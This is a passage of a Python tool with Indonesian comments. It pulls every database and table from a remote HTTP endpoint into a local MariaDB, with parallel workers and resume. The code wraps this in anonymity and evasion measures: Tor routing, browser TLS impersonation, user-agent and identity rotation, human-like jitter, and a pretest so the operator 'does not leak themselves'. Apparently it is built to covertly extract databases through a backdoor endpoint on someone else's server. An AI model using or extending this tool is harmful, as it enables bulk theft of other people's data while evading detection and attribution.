                          " (implikasi: mengaktifkan --secure)")
    sec.add_argument("--tor", action="store_true",
                     help="rutekan lewat Tor (socks5h://127.0.0.1:9050); "
                          "implikasi: --secure")
    sec.add_argument("--tor-port", type=int, default=None,
                     help="port SOCKS Tor (default 9050)")
    sec.add_argument("--impersonate", default=None,
                     help="TLS-impersonation via curl_cffi (mis. chrome131, "
                          "edge127, safari17_0); implikasi: --secure")
    sec.add_argument("--jitter", default=None,
                     help="jeda acak antar request 'min,max' detik (mis. 0.3,1.5)")
    sec.add_argument("--no-rotate-ua", action="store_true",
                     help="matikan rotasi User-Agent")
    sec.add_argument("--seed", type=int, default=None,
                     help="seed RNG (UA/jitter reproducible untuk validasi)")
    sec.add_argument("--debug", action="store_true",
                     help="cetak UA & sleep tiap request ke stderr")
    sec.add_argument("--anon-selftest", action="store_true",
                     help="tampilkan konfigurasi security lalu keluar")
    sec.add_argument("--anon-selftest-live", action="store_true",
                     help="self-test NYATA: tembak endpoint, cek IP exit & JA3")
    sec.add_argument("--rotate-every", type=int,
                     default=int(os.environ.get("TARIK_ROTATE_EVERY", "0") or 0),
                     help="ganti identitas (exit+cookie+UA) tiap N request "
                          "(0=off; default dari TARIK_ROTATE_EVERY)")
    sec.add_argument("--rotate-mode", choices=("isolate", "newnym"),
                     default=os.environ.get("TARIK_ROTATE_MODE", "isolate"),
                     help="cara rotasi: isolate (halus) | newnym (semua circuit)")
    sec.add_argument("--opsec-strict", action="store_true",
                     default=str(os.environ.get("TARIK_OPSEC_STRICT", "")).lower()
                     in ("1", "true", "yes", "on"),
                     help="TOLAK request yang membawa identifier "
                          "(auth/cookie/email/token panjang)")
    sec.add_argument("--jitter-dist", choices=("uniform", "exp"),
                     default=os.environ.get("TARIK_JITTER_DIST", "uniform"),
                     help="distribusi jitter (exp lebih menyerupai manusia)")
    sec.add_argument("--no-pretest", action="store_true",
                     help="lewati pretest anonimitas sebelum dump (tidak "
                          "disarankan saat pakai security)")
    sec.add_argument("--force", action="store_true",
                     help="lanjutkan dump walau pretest anonimitas GAGAL")
    # --- tampilan / diagnostik ---
    diag = ap.add_argument_group("tampilan & diagnostik")
    diag.add_argument("--live", action="store_true",
                      help="tampilkan status live 1-baris: fase (SISI KITA / "
                           "MENUNGGU ENDPOINT), durasi, jumlah request")
    diag.add_argument("--timeout", type=int,
                      default=int(os.environ.get("TARIK_TIMEOUT", "60") or 60),
                      help="timeout per-request ke endpoint, detik (default 60)")
    diag.add_argument("--retries", type=int,
                      default=int(os.environ.get("TARIK_RETRIES", "2") or 2),
                      help="jumlah percobaan ULANG saat request gagal transient "
                           "(timeout/koneksi); HTTP 4xx/5xx tidak di-retry "
                           "(default 2)")
    diag.add_argument("--retry-wait", type=float,
                      default=float(os.environ.get("TARIK_RETRY_WAIT", "3") or 3),
                      help="backoff dasar antar percobaan, detik (×nomor "
                           "percobaan; default 3)")
    diag.add_argument("--no-rotate-on-retry", action="store_true",
                      help="jangan ganti circuit/identitas Tor antar percobaan")
    diag.add_argument("--log-file", default=os.environ.get("TARIK_LOG_FILE"),
                      help="file transcript request/response (JSONL, realtime). "
                           "Default: auto dump_http_<timestamp>.jsonl")
    diag.add_argument("--no-log-file", action="store_true",
                      help="matikan transcript ke file")
    diag.add_argument("--log-max-resp", type=int,
                      default=int(os.environ.get("TARIK_LOG_MAX_RESP", "100000")
                                  or 100000),
                      help="batas char response yang ditulis ke transcript "
                           "(0 = tanpa batas; hati-hati ukuran file)")
    diag.add_argument("--workers", type=int,
                      default=int(os.environ.get("TARIK_WORKERS", "1") or 1),
                      help="jumlah worker paralel untuk fase dump (default 1). "
                           ">1 wajib Tor/proxy.")
    args = ap.parse_args()

    # resolusi endpoint
    endpoint = args.endpoint
    if not endpoint and args.url:
        endpoint = args.url.rstrip("/") + "/tarik"
    if not endpoint:
        endpoint = "https://localhost:8000/tarik"

    # --- tentukan apakah layer security dipakai ---
    # Security ON by default (opt-out --no-secure). Paralel & target sungguhan
    # mengandalkan ini; matikan eksplisit hanya untuk server lokal sendiri.
    use_secure = not args.no_secure

    security = None
    if use_secure:
        seclayer = load_security_module()
        tor_proxy = (f"socks5h://127.0.0.1:{args.tor_port}"
                     if args.tor_port else None)
        # JANGAN paksa verify=False (default consumer) ke SecurityLayer — itu
        # mematikan verifikasi sertifikat & membuka MITM exit-node. Kirim True
        # hanya bila operator eksplisit --verify / TARIK_VERIFY; selain itu
        # biarkan default SecurityLayer (verify=True).
        verify_override = True if args.verify else None
        security = seclayer.from_env(
            proxy=args.proxy, tor=args.tor, tor_proxy=tor_proxy,
            impersonate=args.impersonate, jitter=args.jitter,
            rotate_ua=not args.no_rotate_ua, seed=args.seed, debug=args.debug,
            verify=verify_override, rotate_every=args.rotate_every,
            rotate_mode=args.rotate_mode, opsec_strict=args.opsec_strict,
            jitter_dist=args.jitter_dist)

    if args.anon_selftest:
        print(security.selftest_text(endpoint))
        return
    if args.anon_selftest_live:
        text, ok = security.selftest_live()
        print(text)
        sys.exit(0 if ok else 1)

    global LIVE, REQLOG
    LIVE = Live(enabled=args.live)
    if args.no_log_file:
        REQLOG = ReqLog(None, max_resp=args.log_max_resp)
    else:
        log_path = args.log_file or time.strftime("dump_http_%Y%m%d_%H%M%S.jsonl")
        REQLOG = ReqLog(log_path, max_resp=args.log_max_resp)

    t = Tarik(endpoint, kunci=args.kunci, verify=args.verify,
              timeout=args.timeout, security=security,
              retries=args.retries, retry_wait=args.retry_wait,
              rotate_on_retry=not args.no_rotate_on_retry)

    if security:
        bits = ["Tor" if getattr(security, "is_tor", False)
                else (security.proxy_url or "proxy")]
        if security.impersonate:
            bits.append(f"impersonate={security.impersonate}")
        if getattr(security, "rotate_every", 0):
            bits.append(f"rotate/{security.rotate_every}")
        sec_desc = "AKTIF (" + ", ".join(bits) + ")"
    else:
        sec_desc = "tidak (koneksi langsung)"
    log(f"Source    : {endpoint}")
    log(f"Security  : {sec_desc}")
    log(f"Timeout   : {args.timeout}s/request")
    if REQLOG.path:
        log(f"Transcript: {REQLOG.path} (realtime; `tail -f` untuk pantau)")

    # --- PRETEST anonimitas: tembak situs cek SEBELUM menyentuh endpoint asli,
    #     supaya kalau anonimitas bocor kita berhenti sebelum membocorkan diri.
    if security and not args.no_pretest:
        stage("Pretest anonimitas (check.torproject.org, ipinfo.io, "
              "tls.browserleaks.com)")
        try:
            text, ok = security.selftest_live()
        except Exception as e:  # noqa: BLE001
            log(f"pretest gagal: {type(e).__name__}: {e}", "ERR")
            if not args.force:
                log("berhenti (pakai --force untuk lanjut, --no-pretest untuk "
                    "lewati pretest).", "ERR")
                REQLOG.close()
                sys.exit(1)
            text, ok = "(pretest error, dilewati karena --force)", False
        for ln in text.splitlines():
            log(ln, "+", indent=1)
        if not ok and not args.force:
            log("Anonimitas BELUM aman — dump dibatalkan agar kamu tak "
                "membocorkan diri. Perbaiki, atau pakai --force bila sengaja.",
                "ERR")
            REQLOG.close()
            sys.exit(2)
        if not ok:
            log("Anonimitas gagal tapi --force diberikan; lanjut.", "!")

    _REAL_IP = None
    validate_workers(args.workers, has_remote=bool(security and security.proxy_url))
    if use_secure and args.workers > 1:
        _REAL_IP = seclayer.capture_real_ip()

    sink = None
    LIVE.start()
    try:
        if args.db:
            dbs = [args.db]
            log(f"Database dibatasi ke: `{args.db}`")
        else:
            dbs = discover_databases(t, args.include_system)

        if args.list:
            stage("Listing tabel + hitung baris (tanpa dump)")
            for db in dbs:
                print(f"[{db}]")
                for name, ttype in discover_tables(t, db):
                    cnt = (table_count(t, db, name)
                           if ttype == "BASE TABLE" else "-")
                    print(f"   {name:<40} {ttype:<12} rows={cnt}")
            log("Listing selesai", "+")
            return

        progmod = load_progress_module()
        install_pause_handler()

        dest_conf = dict(
            host=os.environ.get("DEST_DB_HOST", "127.0.0.1"),
            port=int(os.environ.get("DEST_DB_PORT", "3306")),
            user=os.environ.get("DEST_DB_USER", "admin"),
            password=os.environ.get("DEST_DB_PASS", "admin"),
            charset="utf8mb4",
        )
        stage(f"Koneksi MariaDB tujuan "
              f"{dest_conf['user']}@{dest_conf['host']}:{dest_conf['port']}")
        sink = MariaDBSink(dest_conf)
        log(f"terhubung: {sink.label}", "+")

        if args.dest_db and len(dbs) > 1:
            log("--dest-db dengan banyak sumber; tabel digabung ke satu "
                "tujuan (rawan tabrakan nama)", "!")

        ensured = set()
        for db in dbs:
            target = args.dest_db or db
            sink.ensure_database(
                target, fresh=args.fresh and target not in ensured)
            ensured.add(target)
            log(f"=== DB `{db}` -> `{target}` ===")

            tables = discover_tables(t, db)
            base = [name for name, ttype in tables if ttype != "VIEW"]
            views = [name for name, ttype in tables if ttype == "VIEW"]

            # pass 1: schema (idempotent) supaya count_dest aman.
            if not args.no_create:
                # 1a) tabel dulu (FK checks sudah off di sink).
                stage(f"Buat {len(base)} tabel di `{target}`", indent=1)
                for name in base:
                    _STAGE["desc"] = f"buat tabel `{name}`"
                    sink.execute(idempotent_ddl(
                        get_create(t, db, name, False), False))

                # 1b) view: ambil semua DDL dulu, lalu ULANG-COBA buat sampai
                #     tak ada kemajuan. View yg berhasil membuka jalan bagi yg
                #     bergantung padanya — menyelesaikan urutan dependensi
                #     antar-view tanpa parsing SQL.
                if views:
                    stage(f"Ambil DDL {len(views)} view", indent=1)
                    ddl = {}
                    for name in views:
                        _STAGE["desc"] = f"SHOW CREATE VIEW `{name}`"
                        ddl[name] = idempotent_ddl(
                            get_create(t, db, name, True), True)

                    _ok, failed = create_views_with_retry(sink, ddl)
                    if failed:
                        log(f"{len(failed)} view tak terselesaikan (dependensi "
                            f"tak terpenuhi/siklus). Dilewati; data tabel tetap "
                            f"di-dump. Contoh:", "!", 2)
                        for name in list(failed)[:5]:
                            log(f"`{name}`: {failed[name]}", "!", 3)
                log("schema siap", "+", 1)

            stage(f"Hitung baris {len(base)} tabel (sumber & tujuan)", indent=1)
            src_counts, deferred = {}, []
            for name in base:
                _STAGE["desc"] = f"COUNT(*) `{name}`"
                try:
                    src_counts[name] = table_count(t, db, name)
                except Exception as e:  # noqa: BLE001
                    log(f"COUNT(*) `{name}` tetap gagal setelah retry: "
                        f"{type(e).__name__}: {e}", "!", 2)
                    log("tabel ini DITUNDA (dilewati run ini, dicoba lagi saat "
                        "kamu jalankan ulang / resume).", "!", 2)
                    deferred.append(name)
            base = [n for n in base if n not in deferred]   # dump yg terhitung
            grand = sum(src_counts.values())
            done0 = sum(sink.count_dest(n) for n in base)
            log(f"sumber={grand} baris, sudah di tujuan={done0}, "
                f"sisa={grand - done0}"
                + (f"; {len(deferred)} tabel ditunda" if deferred else ""),
                "+", 1)

            # pass 2: dump data
            import parallel as PL
            if args.workers <= 1:
                # --- jalur sekuensial (perilaku lama, tetap dipertahankan) ---
                progress = progmod.Progress(grand, done_already=done0)
                for i, name in enumerate(base, 1):
                    stage(f"Dump `{db}`.`{name}` ({i}/{len(base)}) "
                          f"~{src_counts[name]} baris", indent=1)
                    columns = discover_columns(t, db, name)
                    dump_table_data(t, db, name, columns, sink, args.batch,
                                    progress, src_counts[name])
                progress.close()
            else:
                # --- jalur paralel (LIVE dashboard; tidak pakai Progress bar) ---
                stage(f"Dump paralel {len(base)} tabel, {args.workers} worker",
                      indent=1)
                # Aktifkan dashboard paralel (bila --live)
                LIVE.enable_parallel(f"{db} → {target}", args.workers)
                LIVE.set_total(grand)
                sink.ensure_checkpoint()
                metas = [build_table_meta(t, db, name, src_counts[name])
                         for name in base]
                plan = PL.build_plan(metas, args.batch)
                # buang jendela pk_range yang sudah tercatat checkpoint (resume)
                resumed = []
                done_cache = {}
                for task in plan:
                    if task.lane == "pk_range":
                        done = done_cache.get(task.table)
                        if done is None:
                            done = sink.load_done(task.table)
                            done_cache[task.table] = done
                        if (task.lo, task.hi) in done:
                            continue
                    resumed.append(task)

                def _make_client(_wid):
                    sec_w = seclayer.from_env(
                        proxy=args.proxy, tor=args.tor, tor_proxy=tor_proxy,
                        impersonate=args.impersonate, jitter=args.jitter,
                        rotate_ua=not args.no_rotate_ua, seed=args.seed,
                        debug=args.debug, verify=verify_override,
                        rotate_every=args.rotate_every, rotate_mode=args.rotate_mode,
                        opsec_strict=args.opsec_strict, jitter_dist=args.jitter_dist)
                    if not PL.pretest_worker(sec_w, real_ip=_REAL_IP,
                                             tries=3, log=log):
                        raise RuntimeError(
                            f"worker {_wid}: pretest anonimitas gagal 3x")
                    return Tarik(endpoint, kunci=args.kunci, verify=args.verify,
                                 timeout=args.timeout, security=sec_w,
                                 retries=args.retries, retry_wait=args.retry_wait,
                                 rotate_on_retry=not args.no_rotate_on_retry)

                # Precompute resume cursors in the main thread (single-threaded here)
                # so workers never touch the sink (pymysql is not thread-safe).
                for task in resumed:
                    if task.lane == "keyset":
                        task.resume_after = sink.max_pk(task.table, task.pk_col)
                    elif task.lane == "offset":
                        task.resume_offset = sink.count_dest(task.table)

                summary = PL.run_parallel(
                    resumed, make_client=_make_client, sink=sink,
                    nworkers=args.workers, batch=args.batch,
                    on_rows=LIVE.add_rows, stop_flag=_STOP, log=log,
                    dash=LIVE)
                if summary["fatal"] is not None:
                    raise summary["fatal"]
                if summary["deferred"]:
                    log(f"{len(summary['deferred'])} tabel ditunda: "
                        + ", ".join(f"`{n}`" for n in summary["deferred"]), "!", 1)
                if summary["paused"]:
                    raise Paused()
            if deferred:
                log(f"{len(deferred)} tabel ditunda (COUNT gagal): "
                    + ", ".join(f"`{n}`" for n in deferred[:8])
                    + (" …" if len(deferred) > 8 else "")
                    + " — jalankan ulang perintah yang sama untuk lanjut.", "!", 1)

        sink.finish()
        LIVE.stop()
        REQLOG.close()
        log(f"SELESAI — {LIVE.req_count} request ke endpoint "
            f"(net ~{LIVE.net_total:.0f}s, sisi kita ~{LIVE.local_total:.0f}s)",
            "+")

    except Paused:
        LIVE.stop()
        REQLOG.close()
        if sink:
            sink.finish()
        log(f"berhenti setelah {LIVE.req_count} request; jalankan perintah "
            f"yang sama untuk lanjut.", "!")
        sys.exit(130)
    except Exception as e:  # noqa: BLE001
        LIVE.stop()
        # TANPA tafsiran. Cetak exception apa adanya + exchange endpoint
        # terakhir (payload, response, status/latency/fase). Diagnosis = milikmu.
        log(f"GAGAL saat: {_STAGE['desc']}", "ERR")
        log(f"{type(e).__name__}: {e}", "ERR")
        dump_last_exchange()
        if REQLOG.path:
            log(f"transcript lengkap (semua request/response): {REQLOG.path}", "*")
        log(f"total {LIVE.req_count} request terkirim sebelum gagal.", "*")
        REQLOG.close()
        if sink:
            try:
                sink.finish()
            except Exception:
                pass
        sys.exit(1)


if __name__ == "__main__":
    main()